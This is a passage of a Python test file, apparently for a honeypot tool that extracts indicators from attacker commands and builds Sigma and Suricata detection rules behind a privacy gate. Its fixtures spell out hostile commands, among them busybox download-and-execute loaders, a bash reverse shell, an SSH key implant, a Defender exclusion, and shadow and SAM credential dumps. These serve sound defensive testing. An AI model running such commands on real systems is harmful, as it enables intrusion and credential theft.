"""Stage 97: indicators read out of commands (iocs.py) and the rule files built from the record
(detections.py), the CLI, and the feed files that are off until the config turns them on.

Every address here is a documentation address. The feed's own rule (FeedCache._publishable) refuses
those too, because they are not public, so most tests use doc_gate(): the real gate with only that
one check swapped for FeedCache._never_named, which is what refuses hidden, excluded and private
addresses. RealGate checks the unchanged gate."""
import base64
import contextlib
import io
import json
import os
import sqlite3
import struct
import sys
import tempfile
import time
import unittest
import uuid

import yaml
from fastapi.testclient import TestClient

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from tools import detections as cli
from uninvited import detections as D
from uninvited import iocs
from uninvited.app import Hub, build_app
from uninvited.core import Config, Knock
from uninvited.feeds import NAMES, FeedCache
from uninvited.store import Store

HIDDEN = "198.51.100.200"          # dashboard.hide: it and the rest of 198.51.100.0/24 are never written
OWN = "10.66.0.4"                # the operator's own network
PRIVATE = "192.168.1.50"
SENDERS = ("192.0.2.10", "192.0.2.11", "203.0.113.12")
T0 = 1_765_000_000


def doc_gate(hide=(HIDDEN,), exclude=()):
    g = iocs.gate({"dashboard": {"hide": list(hide)}, "feed": {"exclude": list(exclude)}})
    g.cache._publishable = lambda ip, rdns=None: g.cache._never_named_ok(ip)
    return g


def xmr_address():
    raw = bytes([18]) + bytes(range(1, 65))
    return iocs.xmr_encode(raw + iocs.keccak256(raw)[:4])


def ssh_blob(seed=0):
    return base64.b64encode(struct.pack(">I", 7) + b"ssh-rsa" + b"".join(
        __import__("hashlib").sha256(bytes([seed, i])).digest() for i in range(7))).decode()


XMR = xmr_address()
LOADER = ("/bin/busybox wget http://203.0.113.5/wget.sh -O- | sh;/bin/busybox tftp -g 203.0.113.5 -r tftp.sh -l- | sh;"
          "/bin/busybox ftpget 203.0.113.5 ftpget.sh ftpget.sh && sh ftpget.sh;curl http://203.0.113.5/curl.sh -o- | sh")
CHATTR = "cd ~; chattr -ia .ssh; lockr -ia .ssh"
MARKER = "/bin/busybox hostname PBOC"
WIN_MD = r"cmd /c md C:\ProgramData\WinHost 2>nul & attrib +h C:\ProgramData\WinHost"
WIN_PS = r"""cmd /c powershell -nop -c "Add-MpPreference -ExclusionPath 'C:\ProgramData\WinHost'\""""
UNAME = "uname -s -v -n -r -m"
KEY = f"echo ssh-rsa {ssh_blob()} mdrfckr >> ~/.ssh/authorized_keys"
MINER = f"./xmrig -o pool.example.com:3333 -u {XMR} -p x"
LINES = (LOADER, CHATTR, MARKER, WIN_MD, WIN_PS, UNAME, KEY, MINER)
PHPUNIT = "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"
SHA = "ab12" * 16


def record(senders=(*SENDERS, HIDDEN, OWN, PRIVATE), lines=LINES):
    rec = D.empty_record()
    for n, ip in enumerate(senders):
        for line in lines:
            rec["commands"].append({"ts": T0 + n * 100, "ip": ip, "cmd": line, "os": D.os_of(line),
                                    "family": "PBOC" if "busybox" in line else "", "fetch": []})
        rec["http"].append({"exploit": "PHPUnit eval-stdin RCE", "method": "POST", "path": PHPUNIT, "agent": "",
                            "payload": "p1", "ip": ip, "first_ts": T0, "last_ts": T0 + 500, "count": 2})
    rec["payloads"]["p1"] = b"POST /x HTTP/1.1\r\nHost: a\r\n\r\n<?php echo md5('phpunit_probe_marker');"
    rec["droppers"].append({"url": "http://203.0.113.9:43777/Mozi.a", "host": "203.0.113.9", "port": 43777,
                            "scheme": "http", "file": "Mozi.a", "family": "Mozi", "first_ts": T0, "last_ts": T0 + 900,
                            "hits": 7, "sources": list(SENDERS[:2]), "self_hosted": False})
    rec["artifacts"].append({"sha256": SHA, "size": 1000, "kind": "elf", "arch": "mips", "family": "Mozi",
                             "strings": ["libc.so.6", "/bin/busybox PBOC", "dvrHelper_kill_all", "POST /cdn-cgi/ HTTP",
                                         "TSource Engine Query", "malloc", "__libc_start_main"],
                             "sources": [SENDERS[0]], "first_ts": T0, "last_ts": T0 + 900})
    return rec


def found(text, kind):
    return [i for i in iocs.extract(text) if i["type"] == kind]


def values(text, kind):
    return [i["value"] for i in found(text, kind)]


# ----------------------------------------------------------------------------- extractors

class Addresses(unittest.TestCase):
    def test_plain_addresses(self):
        self.assertEqual(values(LOADER, "ipv4"), ["203.0.113.5"])
        self.assertEqual(values("nc 2001:db8::5 4444", "ipv6"), ["2001:db8::5"])
        self.assertEqual(values("ssh root@[2001:db8::7]", "ipv6"), ["2001:db8::7"])

    def test_one_decimal_number_in_a_host_position(self):
        hit = found("wget http://3405803781/a", "url")[0]
        self.assertEqual((hit["value"], hit["written"]), ("http://203.0.113.5/a", "3405803781"))
        self.assertEqual(values("wget http://3405803781/a", "ipv4"), ["203.0.113.5"])
        self.assertEqual(values("ping 3405803781", "ipv4"), ["203.0.113.5"])

    def test_a_bare_number_elsewhere_is_not_an_address(self):
        self.assertEqual(values("sleep 3405803781; echo 3405803781", "ipv4"), [])

    def test_hex_and_octal(self):
        self.assertEqual(values("curl 0xCB007105/b", "ipv4"), ["203.0.113.5"])
        self.assertEqual(values("wget http://031300070405/x", "ipv4"), ["203.0.113.5"])
        self.assertEqual(values("wget http://0313.0.0161.05/c", "ipv4"), ["203.0.113.5"])
        self.assertEqual(values("ping 0xcb.0x0.0x71.0x5", "ipv4"), ["203.0.113.5"])
        self.assertEqual(iocs.parse_v4("0xCB007105"), ("203.0.113.5", True))
        self.assertEqual(iocs.parse_v4("203.0.113.5"), ("203.0.113.5", False))
        self.assertIsNone(iocs.parse_v4("300.1.1.1"))

    def test_hex_escapes_ifs_and_quote_splitting(self):
        line = "w'g'et${IFS}\\x68\\x74\\x74\\x70://198.51.100.7/z"
        hit = found(line, "url")[0]
        self.assertEqual(hit["value"], "http://198.51.100.7/z")
        self.assertEqual(hit["where"], "command:deobfuscated")
        self.assertEqual(iocs.deobfuscate('w""get$IFS$9-O-'), "wget -O-")
        self.assertEqual(iocs.deobfuscate("\\167\\147\\145\\164 x"), "wget x")

    def test_base64_is_decoded_one_level_only(self):
        inner = base64.b64encode(b"wget http://203.0.113.9/x.sh -O /tmp/x").decode()
        hit = found(f"echo {inner} | base64 -d | sh", "url")[0]
        self.assertEqual((hit["value"], hit["where"]), ("http://203.0.113.9/x.sh", "command:base64"))
        twice = base64.b64encode(f"echo {inner} | base64 -d".encode()).decode()
        self.assertEqual(found(f"echo {twice} | base64 -d | sh", "url"), [])

    def test_powershell_encoded_command(self):
        enc = base64.b64encode("iwr http://203.0.113.9/a.ps1".encode("utf-16-le")).decode()
        self.assertEqual(values(f"powershell -enc {enc}", "url"), ["http://203.0.113.9/a.ps1"])

    def test_a_version_number_is_not_an_address(self):
        self.assertEqual(values("curl -A 'Mozilla/5.0 Chrome/120.0.0.0' http://203.0.113.5/", "ipv4"), ["203.0.113.5"])

    def test_host_port(self):
        self.assertEqual(values("nc 203.0.113.5:4444", "hostport"), ["203.0.113.5:4444"])
        self.assertEqual(values("bash -i >& /dev/tcp/198.51.100.9/4444 0>&1", "hostport"), ["198.51.100.9:4444"])
        self.assertEqual(values(MINER, "hostport"), ["pool.example.com:3333"])
        self.assertEqual(values("echo run.sh:12", "hostport"), [])


class Names(unittest.TestCase):
    def test_file_names_are_not_domains(self):
        self.assertEqual(values(LOADER, "domain"), [])
        for name in ("wget.sh", "tftp.sh", "index.php", "a.tar.gz", "bot.pl", "setup.exe", "libc.so.6"):
            self.assertFalse(iocs.domain_ok(name), name)
            self.assertEqual(values(f"cat {name}", "domain"), [], name)

    def test_real_names(self):
        self.assertEqual(values(MINER, "domain"), ["pool.example.com"])
        self.assertTrue(iocs.domain_ok("cdn.example.net"))
        self.assertFalse(iocs.domain_ok("example.sh"))
        self.assertTrue(iocs.domain_ok("example.sh", context=True))      # a URL's host may end in .sh
        self.assertEqual(values("wget http://example.sh/x", "domain"), ["example.sh"])


class Urls(unittest.TestCase):
    def test_the_loader_line(self):
        self.assertEqual(sorted(values(LOADER, "url")),
                         ["ftp://203.0.113.5/ftpget.sh", "http://203.0.113.5/curl.sh", "http://203.0.113.5/wget.sh",
                          "tftp://203.0.113.5/tftp.sh"])

    def test_scheme_less_arguments(self):
        self.assertEqual(values("wget example.com/x.sh", "url"), ["http://example.com/x.sh"])
        self.assertEqual(values("curl -o /tmp/a 203.0.113.5:8080/a", "url"), ["http://203.0.113.5:8080/a"])
        self.assertEqual(values("tftp 203.0.113.5 -c get bot.mips", "url"), ["tftp://203.0.113.5/bot.mips"])
        self.assertEqual(values("ftpget -u a -p b -P 2121 203.0.113.5 l.sh r.sh", "url"), ["ftp://203.0.113.5:2121/r.sh"])
        self.assertEqual(values("wget -O out.sh", "url"), [])

    def test_defanged_and_credentials(self):
        self.assertEqual(values("hxxp://203[.]0[.]113[.]5/a", "url"), ["http://203.0.113.5/a"])
        self.assertEqual(values("wget ftp://user:pw@203.0.113.5/a", "url"), ["ftp://203.0.113.5/a"])
        self.assertEqual(iocs.refang("hxxps://a[.]example[.]com/x"), "https://a.example.com/x")

    def test_defanged_form_is_never_a_link(self):
        for ind in iocs.extract(LOADER + "; " + MINER):
            self.assertNotRegex(ind["defanged"], r"(?i)\b(?:https?|ftp)://")
            if ind["type"] in ("ipv4", "domain", "hostport", "pool", "url"):
                self.assertIn("[.]", ind["defanged"])


class Files(unittest.TestCase):
    def test_written_and_run(self):
        self.assertEqual(sorted(values(LOADER, "file")), ["ftpget.sh", "tftp.sh"])
        self.assertEqual(values(CHATTR, "file"), [".ssh"])
        self.assertEqual(values(KEY, "file"), ["~/.ssh/authorized_keys"])
        self.assertEqual(values(WIN_MD, "file"), [r"C:\ProgramData\WinHost"])
        self.assertEqual(values(WIN_PS, "file"), [r"C:\ProgramData\WinHost"])
        got = {i["value"]: i["action"] for i in found("wget http://203.0.113.5/x -O /tmp/x; chmod 777 /tmp/x; /tmp/x", "file")}
        self.assertEqual(got, {"/tmp/x": "write"})
        self.assertEqual(found("./xmrig -B", "file")[0]["action"], "run")
        self.assertEqual(values("ls 2>/dev/null; echo hi > /dev/null", "file"), [])


class Keys(unittest.TestCase):
    def test_key_type_fingerprint_comment(self):
        hit = found(KEY, "ssh-key")[0]
        import hashlib
        blob = base64.b64decode(ssh_blob())
        want = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
        self.assertEqual((hit["key_type"], hit["fingerprint"], hit["comment"]), ("ssh-rsa", want, "mdrfckr"))
        self.assertEqual(hit["value"], want)

    def test_a_blob_that_is_not_a_key_is_refused(self):
        self.assertEqual(found("echo ssh-rsa " + "A" * 80 + " x", "ssh-key"), [])


class Wallets(unittest.TestCase):
    def test_keccak(self):
        self.assertEqual(iocs.keccak256(b"").hex(), "c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470")

    def test_monero(self):
        self.assertEqual(len(XMR), 95)
        hit = found(MINER, "wallet")[0]
        self.assertEqual((hit["value"], hit["currency"], hit["checksum"]), (XMR, "XMR", "valid"))
        broken = XMR[:-1] + ("2" if XMR[-1] != "2" else "3")
        self.assertEqual(found(MINER.replace(XMR, broken), "wallet"), [])

    def test_bitcoin(self):
        legacy, bech, taproot = ("1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2", "bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4",
                                 "bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vqzk5jj0")
        for addr in (legacy, bech, taproot):
            self.assertEqual(values(f"echo {addr}", "wallet"), [addr], addr)
        self.assertEqual(values("echo 1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN3", "wallet"), [])
        self.assertEqual(values("echo bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t5", "wallet"), [])

    def test_ethereum(self):
        good = "0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed"
        self.assertEqual(found(f"echo {good}", "wallet")[0]["checksum"], "valid")
        self.assertEqual(found(f"echo {good.lower()}", "wallet")[0]["checksum"], "none")
        self.assertEqual(found(f"echo {good[:-1]}D", "wallet"), [])
        self.assertEqual(found(f"echo {good}", "hash"), [])

    def test_pool_arguments(self):
        hit = found(MINER, "pool")[0]
        self.assertEqual((hit["value"], hit["host"], hit["port"], hit["user"]), ("pool.example.com:3333", "pool.example.com", 3333, XMR))
        self.assertEqual(values("./m --url=stratum+tcp://203.0.113.5:4444 --user=w.rig1", "pool"), ["203.0.113.5:4444"])
        self.assertEqual(values("curl -o out.bin -u me:pw http://203.0.113.5/x", "pool"), [])


class Others(unittest.TestCase):
    def test_hashes_by_length_and_context(self):
        md5, sha1 = "9f86d081884c7d659a2f0fde3a11bf27", "2fd4e1c67a2d28fced849ee1bb76e7391b93eb12"
        sha256 = "9f86d081884c7d659a2f0fde3a11bf27ad015a3bf4f1b2b0b822cd15d6c15b0f"
        got = {i["value"]: (i["algorithm"], i["context"]) for i in found(f"echo {md5} x | md5sum -c; echo {sha1}; sha256sum {sha256}", "hash")}
        self.assertEqual(got[md5], ("md5", "named"))
        self.assertEqual(got[sha1][0], "sha1")
        self.assertEqual(got[sha256], ("sha256", "named"))
        self.assertEqual(found("echo " + "1" * 32, "hash"), [])
        self.assertEqual(found(f"touch /tmp/{md5}", "hash")[0]["context"], "length")

    def test_user_agents(self):
        self.assertEqual(values("curl -A 'Mozilla/5.0 zgrab' http://203.0.113.5/", "user-agent"), ["Mozilla/5.0 zgrab"])
        self.assertEqual(values('wget --user-agent="Hello World" http://203.0.113.5/', "user-agent"), ["Hello World"])
        self.assertEqual(values("curl -H 'User-Agent: xmr-probe/1.0' http://203.0.113.5/", "user-agent"), ["xmr-probe/1.0"])

    def test_cron_lines(self):
        line = "(crontab -l; echo '*/5 * * * * curl -fsSL http://203.0.113.5/c.sh | sh') | crontab -"
        hit = found(line, "cron")[0]
        self.assertEqual((hit["schedule"], hit["command"]), ("*/5 * * * *", "curl -fsSL http://203.0.113.5/c.sh | sh"))
        self.assertIn("hxxp://203[.]0[.]113[.]5", hit["defanged"])
        self.assertEqual(values("echo '@reboot /tmp/.x' >> /etc/crontab", "cron"), ["@reboot /tmp/.x"])
        self.assertEqual(found(UNAME, "cron"), [])

    def test_every_indicator_has_the_four_fields(self):
        for line in LINES:
            for ind in iocs.extract(line):
                self.assertTrue({"type", "value", "defanged", "where"} <= set(ind), ind)
                self.assertIn(ind["type"], iocs.TYPES)

    def test_segments_and_words(self):
        self.assertEqual(iocs.segments("a 2>&1 | b && c; d 'x;y' & e"), ["a 2>&1", "b", "c", "d 'x;y'", "e"])
        self.assertEqual(iocs.words(r"""md "C:\Program Files\x" '' a"""), ["md", r"C:\Program Files\x", "", "a"])
        self.assertEqual(iocs.tool_of(iocs.words("A=1 sudo /bin/busybox wget -q x"))[0], "wget")

    def test_nothing_is_resolved_or_fetched(self):
        import socket
        import urllib.request

        def boom(*a, **k):
            raise AssertionError("network use")
        saved = (socket.getaddrinfo, socket.gethostbyname, socket.create_connection, urllib.request.urlopen)
        socket.getaddrinfo = socket.gethostbyname = socket.create_connection = urllib.request.urlopen = boom
        try:
            for line in LINES:
                iocs.extract(line)
            D.build(record(), doc_gate())
        finally:
            socket.getaddrinfo, socket.gethostbyname, socket.create_connection, urllib.request.urlopen = saved


# ----------------------------------------------------------------------------- the privacy gate

class RealGate(unittest.TestCase):
    """The gate exactly as an instance has it."""

    def setUp(self):
        self.gate = iocs.gate({"dashboard": {"hide": [HIDDEN]}, "feed": {"exclude": ["192.0.2.77"]}})

    def ok(self, text):
        return [i["value"] for i in iocs.extract(text) if iocs.publishable(i, self.gate)]

    def test_it_is_the_feeds_own_rule(self):
        cache = self.gate.cache
        self.assertIsInstance(cache, FeedCache)
        for ip in ("45.9.148.5", HIDDEN, "198.51.100.7", OWN, PRIVATE, "127.0.0.1", "169.254.1.1", "192.0.2.77", "8.8.8.8"):
            self.assertEqual(self.gate.addr_ok(ip), cache._publishable(ip), ip)

    def test_a_public_address_passes_and_the_rest_do_not(self):
        self.assertEqual(self.ok("wget http://45.9.148.5/x.sh"), ["45.9.148.5", "http://45.9.148.5/x.sh"])
        for ip in (HIDDEN, "198.51.100.7", OWN, PRIVATE, "127.0.0.1", "169.254.1.1", "192.0.2.77", "100.64.0.1",
                   "[fe80::1]", "[fd00::1]", "[::1]"):
            self.assertEqual(self.ok(f"wget http://{ip}/x.sh"), [], ip)

    def test_hidden_address_in_other_spellings(self):
        as_int = str(int.from_bytes(bytes(int(p) for p in HIDDEN.split(".")), "big"))
        for spelled in (as_int, hex(int(as_int)), "198.51.100.200".replace(".", "[.]")):
            self.assertEqual(self.ok(f"wget http://{spelled}/x.sh"), [], spelled)
        inner = base64.b64encode(f"wget http://{HIDDEN}/x".encode()).decode()
        self.assertFalse(self.gate.text_ok(f"echo {inner} | base64 -d"))

    def test_a_url_that_names_a_refused_address_elsewhere(self):
        self.assertEqual(self.ok(f"wget http://45.9.148.5/x.sh?ip={OWN}"), ["45.9.148.5"])
        self.assertEqual(self.ok(f"echo '* * * * * curl http://{PRIVATE}/a' | crontab -"), [])

    def test_protected_names_and_test_services(self):
        self.assertEqual(self.ok("curl https://raw.githubusercontent.com/a/b/x.sh"), [])
        self.assertEqual(self.ok("curl ifconfig.me/ip"), [])
        self.assertEqual(self.ok("wget http://printer.local/a"), [])

    def test_planted_values_and_tokens_stay_out(self):
        token = "AKIA" + "IOSFODNN7EXAMPLE"
        self.assertFalse(self.gate.text_ok(f"aws configure set aws_access_key_id {token}"))
        ind = iocs.indicator("user-agent", f"probe {token}", "command")
        self.assertFalse(iocs.publishable(ind, self.gate))
        from uninvited import dbkit
        planted = [p for p in dbkit.planted() if p and len(p) >= 8]
        if planted:
            self.assertFalse(self.gate.text_ok(f"mysql -p{planted[0]} -e 'select 1'"))

    def test_senders(self):
        self.assertTrue(self.gate.sender_ok("192.0.2.10"))
        for ip in (HIDDEN, "198.51.100.7", OWN, PRIVATE, "192.0.2.77", "not an address"):
            self.assertFalse(self.gate.sender_ok(ip), ip)

    def test_a_gate_from_a_cache_a_config_or_nothing(self):
        self.assertIs(iocs.gate(self.gate), self.gate)
        self.assertIs(iocs.gate(self.gate.cache).cache, self.gate.cache)
        self.assertFalse(iocs.gate(None).addr_ok(PRIVATE))
        self.assertFalse(iocs.gate(Config({"dashboard": {"hide": [HIDDEN]}})).sender_ok("198.51.100.9"))

    def test_with_the_real_gate_documentation_addresses_make_no_address_bearing_output(self):
        out = D.build(record(), self.gate)
        for name in ("sigma.yml", "suricata.rules", "yara.yar", "indicators.json", "indicators.csv"):
            for ip in ("203.0.113.5", "203.0.113.9", HIDDEN, OWN, PRIVATE):
                self.assertNotIn(ip, out[name], (name, ip))


class PrivacyInOutput(unittest.TestCase):
    def setUp(self):
        rec = record()
        # The refused addresses also turn up inside what the countable senders typed and were given.
        for ip in SENDERS:
            for bad in (HIDDEN, "198.51.100.33", OWN, PRIVATE, "127.0.0.1"):
                line = f"/bin/busybox wget http://{bad}/bins.sh -O /tmp/b; chmod 777 /tmp/b; nc {bad} 9999"
                rec["commands"].append({"ts": T0, "ip": ip, "cmd": line, "os": "linux", "family": "", "fetch": [
                    iocs.defang(f"http://{bad}/bins.sh")]})
                rec["http"].append({"exploit": "Shell Command Injection", "method": "GET", "path": f"/cgi-bin/{bad}/run.cgi",
                                    "agent": f"scan-from-{bad}", "payload": "", "ip": ip, "first_ts": T0, "last_ts": T0, "count": 1})
        for bad in (HIDDEN, OWN, PRIVATE):
            rec["droppers"].append({"url": f"http://{bad}/m.sh", "host": bad, "port": 80, "scheme": "http", "file": "m.sh",
                                    "family": None, "first_ts": T0, "last_ts": T0, "hits": 3, "sources": list(SENDERS),
                                    "self_hosted": False})
            rec["droppers"].append({"url": f"http://203.0.113.9/get?cb={bad}", "host": "203.0.113.9", "port": 80,
                                    "scheme": "http", "file": "get", "family": None, "first_ts": T0, "last_ts": T0,
                                    "hits": 3, "sources": list(SENDERS), "self_hosted": False})
        rec["artifacts"][0]["strings"] += [f"http://{HIDDEN}/report.php?id=", f"connect {OWN}:6667 now", f"gate {PRIVATE} open"]
        rec["artifacts"].append({"sha256": "cd34" * 16, "size": 5, "kind": "elf", "arch": "arm", "family": "",
                                 "strings": [], "sources": [HIDDEN], "first_ts": T0, "last_ts": T0})
        self.out = D.build(rec, doc_gate())

    def test_no_refused_address_in_any_output(self):
        texts = {k: v for k, v in self.out.items() if isinstance(v, str)}
        texts.update(self.out["sigma"])
        self.assertGreater(len(self.out["sigma"]), 5)
        for name, text in texts.items():
            for bad in (HIDDEN, "198.51.100.", OWN, "10.66.", PRIVATE, "192.168.", "127.0.0.1",
                        "198[.]51[.]100", "192[.]168", "10[.]66"):
                self.assertNotIn(bad, text, (name, bad))

    def test_an_artifact_only_a_hidden_address_sent_is_left_out(self):
        self.assertNotIn("cd34" * 16, self.out["yara.yar"] + self.out["indicators.json"])
        self.assertIn(SHA, self.out["yara.yar"])

    def test_what_may_be_published_still_is(self):
        self.assertIn("203.0.113.5", self.out["indicators.json"])
        self.assertIn("PBOC", self.out["sigma.yml"])


# ----------------------------------------------------------------------------- Sigma

class Sigma(unittest.TestCase):
    def setUp(self):
        self.gate = doc_gate()
        self.rules = D.sigma_rules(record(), self.gate, site="example.org")
        self.by_key = {r["uninvited"]["key"]: r for r in self.rules}

    def test_the_file_parses_and_passes_its_gate(self):
        text = D.sigma_join(self.rules, "example.org")
        self.assertEqual(D.check_sigma(text, "example.org"), [])
        docs = [d for d in yaml.safe_load_all(text) if d]
        self.assertEqual(len(docs), len(self.rules))
        for doc in docs:
            for key in ("title", "id", "status", "description", "references", "author", "date", "tags", "logsource",
                        "detection", "falsepositives", "level"):
                self.assertIn(key, doc)
            self.assertEqual(doc["status"], "experimental")
            self.assertEqual(doc["author"], "Uninvited Intel")
            self.assertEqual(doc["logsource"]["category"], "process_creation")
            self.assertTrue(all(r.startswith("https://example.org/") for r in doc["references"]))
            self.assertTrue(any(t.startswith("attack.t") for t in doc["tags"]))

    def test_ids_are_uuid5_of_the_content_key(self):
        for r in self.rules:
            self.assertEqual(r["id"], str(uuid.uuid5(D.NS, "sigma|" + r["uninvited"]["key"])))
            self.assertEqual(uuid.UUID(r["id"]).version, 5)
        self.assertEqual(len({r["id"] for r in self.rules}), len(self.rules))

    def test_one_rule_for_the_loader_family(self):
        rule = self.by_key["linux|family|PBOC"]
        sels = [v["CommandLine|contains|all"] for k, v in rule["detection"].items() if k != "condition"]
        self.assertIn(["/bin/busybox hostname PBOC"], sels)
        self.assertIn(["/bin/busybox wget", "/wget.sh -O-"], sels)
        self.assertIn(["/bin/busybox tftp -g", "-r tftp.sh -l-"], sels)
        self.assertEqual(rule["detection"]["condition"], "1 of selection_*")
        self.assertEqual(rule["logsource"]["product"], "linux")
        self.assertIn("attack.t1105", rule["tags"])
        self.assertEqual(rule["uninvited"]["sources"], 3)

    def test_addresses_and_per_run_noise_are_dropped(self):
        text = D.sigma_join(self.rules)
        self.assertNotIn("203.0.113.5", text)
        self.assertNotIn("pool.example.com", text.split("Known Mining Wallet")[0])
        self.assertEqual(D.phrases("wget http://203.0.113.5:8080/a.sh -O /tmp/a 2>/dev/null"), ["wget", "/a.sh -O /tmp/a"])

    def test_random_file_names_are_generalised_away(self):
        rec = D.empty_record()
        for n, ip in enumerate(SENDERS):
            name = ("kq7z", "p0xw", "mm3t")[n]
            rec["commands"].append({"ts": T0, "ip": ip, "os": "linux", "family": "", "fetch": [],
                                    "cmd": f"nohup /var/tmp/.cache/{name} --daemon-mode --quiet-start"})
        rules = D.sigma_rules(rec, self.gate)
        self.assertEqual(len(rules), 1)
        sel = rules[0]["detection"]["selection_1"]["CommandLine|contains|all"]
        self.assertEqual(sel, ["nohup", "/var/tmp/.cache/", "--daemon-mode --quiet-start"])

    def test_the_fixed_shapes(self):
        self.assertEqual(self.by_key["linux-authorized-keys-write"]["tags"], ["attack.persistence", "attack.t1098.004"])
        self.assertIn("lockr ", self.by_key["linux-chattr-ssh"]["detection"]["selection_tool"]["CommandLine|contains"])
        self.assertNotIn("linux-cron-write", self.by_key)
        self.assertNotIn("linux-shadow-read", self.by_key)
        rec = record(lines=("(crontab -l; echo '*/5 * * * * /tmp/.x') | crontab -", "cat /etc/shadow",
                            r"reg save hklm\sam C:\Windows\Temp\s.hiv"))
        keys = {r["uninvited"]["key"] for r in D.sigma_rules(rec, self.gate)}
        self.assertLessEqual({"linux-cron-write", "linux-shadow-read", "windows-credential-dump"}, keys)

    def test_windows_lines_from_the_iis_shell(self):
        win = [r for r in self.rules if r["logsource"]["product"] == "windows"]
        text = D.sigma_join(win)
        self.assertIn(r"attrib +h C:\ProgramData\WinHost", text)
        self.assertIn("Add-MpPreference -ExclusionPath", text)
        self.assertTrue(any("attack.t1562.001" in r["tags"] and r["level"] == "high" for r in win))
        self.assertEqual(D.os_of("ls", {"emulated": "nemesiis-vulnerable"}), "windows")
        self.assertEqual(D.os_of("whoami", {}, "C:\\inetpub>"), "windows")
        self.assertEqual(D.os_of("whoami"), "linux")

    def test_key_and_wallet_rules(self):
        fp = iocs.ssh_keys(KEY)[0]["value"]
        rule = self.by_key[f"linux|ssh-key|{fp}"]
        piece = rule["detection"]["selection"]["CommandLine|contains"][0]
        self.assertIn(piece, ssh_blob())
        self.assertNotIn(piece, ssh_blob(seed=9))
        self.assertEqual(self.by_key[f"linux|wallet|{XMR}"]["detection"]["selection"]["CommandLine|contains"], [XMR])

    def test_the_threshold(self):
        self.assertEqual(D.sigma_rules(record(senders=SENDERS[:2]), self.gate), [])
        self.assertTrue(D.sigma_rules(record(senders=SENDERS[:2]), self.gate, min_sources=2))
        # Senders the feed never counts do not make up the number.
        self.assertEqual(D.sigma_rules(record(senders=(*SENDERS[:2], HIDDEN, OWN, PRIVATE, "198.51.100.9")), self.gate), [])

    def test_the_time_window(self):
        self.assertEqual(D.sigma_rules(record(), self.gate, since=T0 + 50), [])
        self.assertEqual(D.sigma_rules(record(), self.gate, until=T0 + 150), [])
        self.assertTrue(D.sigma_rules(record(), self.gate, since=T0, until=T0 + 1000))

    def test_trivial_commands_make_no_rule(self):
        rec = record(lines=("sh", "cat x", "echo ok", "cd /tmp; ls -la", "rm -rf x; ps", "id"))
        self.assertEqual(D.sigma_rules(rec, self.gate), [])

    def test_wildcards_are_escaped(self):
        self.assertEqual(D.sigma_escape("rm -rf /tmp/*"), r"rm -rf /tmp/\*")
        self.assertEqual(D.sigma_escape(r"dir C:\Users\?"), r"dir C:\Users\\\?")


class SigmaGate(unittest.TestCase):
    def rule(self, **change):
        r = D.sigma_rules(record(), doc_gate(), site="example.org")[0]
        r = json.loads(json.dumps(r))
        r.update(change)
        return r

    def det(self, values, mod="contains|all", condition="selection"):
        return {"selection": {f"CommandLine|{mod}": values}, "condition": condition}

    def test_a_good_rule_passes(self):
        self.assertEqual(D.sigma_problems(self.rule(), "example.org"), [])

    def test_trivial_selections_are_rejected(self):
        for values in (["sh"], ["wget"], ["cat", "echo", "sh"], ["ls -la"], ["cd /tmp"], ["-O-"], ["curl"]):
            problems = D.sigma_problems(self.rule(detection=self.det(values)))
            self.assertTrue(any("trivial" in p for p in problems), values)
        for values in (["busybox"], ["/bin/busybox wget", "-O-"], ["uname -s -v -n -r -m"], ["chattr -ia .ssh"]):
            self.assertEqual(D.sigma_problems(self.rule(detection=self.det(values))), [], values)

    def test_the_weakest_way_to_match_counts(self):
        any_of = self.det(["authorized_keys", "sh"], mod="contains")
        self.assertTrue(any("trivial" in p for p in D.sigma_problems(self.rule(detection=any_of))))
        two = {"selection_a": {"CommandLine|contains": ["authorized_keys"]}, "selection_b": {"CommandLine|contains": [">"]}}
        self.assertEqual(D.sigma_problems(self.rule(detection={**two, "condition": "all of selection_*"})), [])
        self.assertTrue(D.sigma_problems(self.rule(detection={**two, "condition": "1 of selection_*"})))
        self.assertTrue(D.sigma_problems(self.rule(detection={**two, "condition": "selection_a or selection_b"})))
        self.assertEqual(D.sigma_problems(self.rule(detection={**two, "condition": "selection_a and selection_b"})), [])
        self.assertTrue(D.sigma_problems(self.rule(detection={**two, "condition": "selection_b and not selection_a"})))

    def test_structure(self):
        cases = {
            "missing id": {"id": None}, "id is not": {"id": "1234"}, "status": {"status": "draft"},
            "level": {"level": "severe"}, "date is not": {"date": "2026/12/01"}, "author": {"author": "someone"},
            "reference points away": {"references": ["https://example.com/x"]},
            "https": {"references": ["http://example.org/x"]}, "ATT&CK": {"tags": ["attack.T1059"]},
            "technique": {"tags": ["attack.execution"]}, "logsource": {"logsource": {"product": "linux"}},
            "not a selection": {"detection": {**self.det(["busybox wget"]), "condition": "selection and other"}},
            "not used": {"detection": {**self.det(["busybox wget"]), "extra": {"CommandLine|contains": ["tftp -g"]}}},
            "known modifiers": {"detection": self.det(["busybox wget"], mod="resembles")},
            "needs a condition": {"detection": {"selection": {"CommandLine|contains": ["busybox wget"]}}},
        }
        for want, change in cases.items():
            problems = D.sigma_problems(self.rule(**change), "example.org")
            self.assertTrue(any(want in p for p in problems), (want, problems))

    def test_check_sigma_on_text(self):
        self.assertTrue(D.check_sigma("title: [unclosed"))
        good = D.sigma_yaml(self.rule())
        self.assertEqual(D.check_sigma(good, "example.org"), [])
        self.assertTrue(any("twice" in p for p in D.check_sigma(good + "---\n" + good)))
        bad = good.replace("status: experimental", "status: wip")
        self.assertTrue(any("status" in p for p in D.check_sigma(bad)))


# ----------------------------------------------------------------------------- Suricata

class Suricata(unittest.TestCase):
    def setUp(self):
        self.gate = doc_gate()
        self.lines = D.suricata_rules(record(), self.gate, site="example.org")
        self.exploit = next(ln for ln in self.lines if "exploit request" in ln)
        self.dropper = next(ln for ln in self.lines if "dropper retrieval" in ln)

    def test_the_exploit_rule(self):
        ln = self.exploit
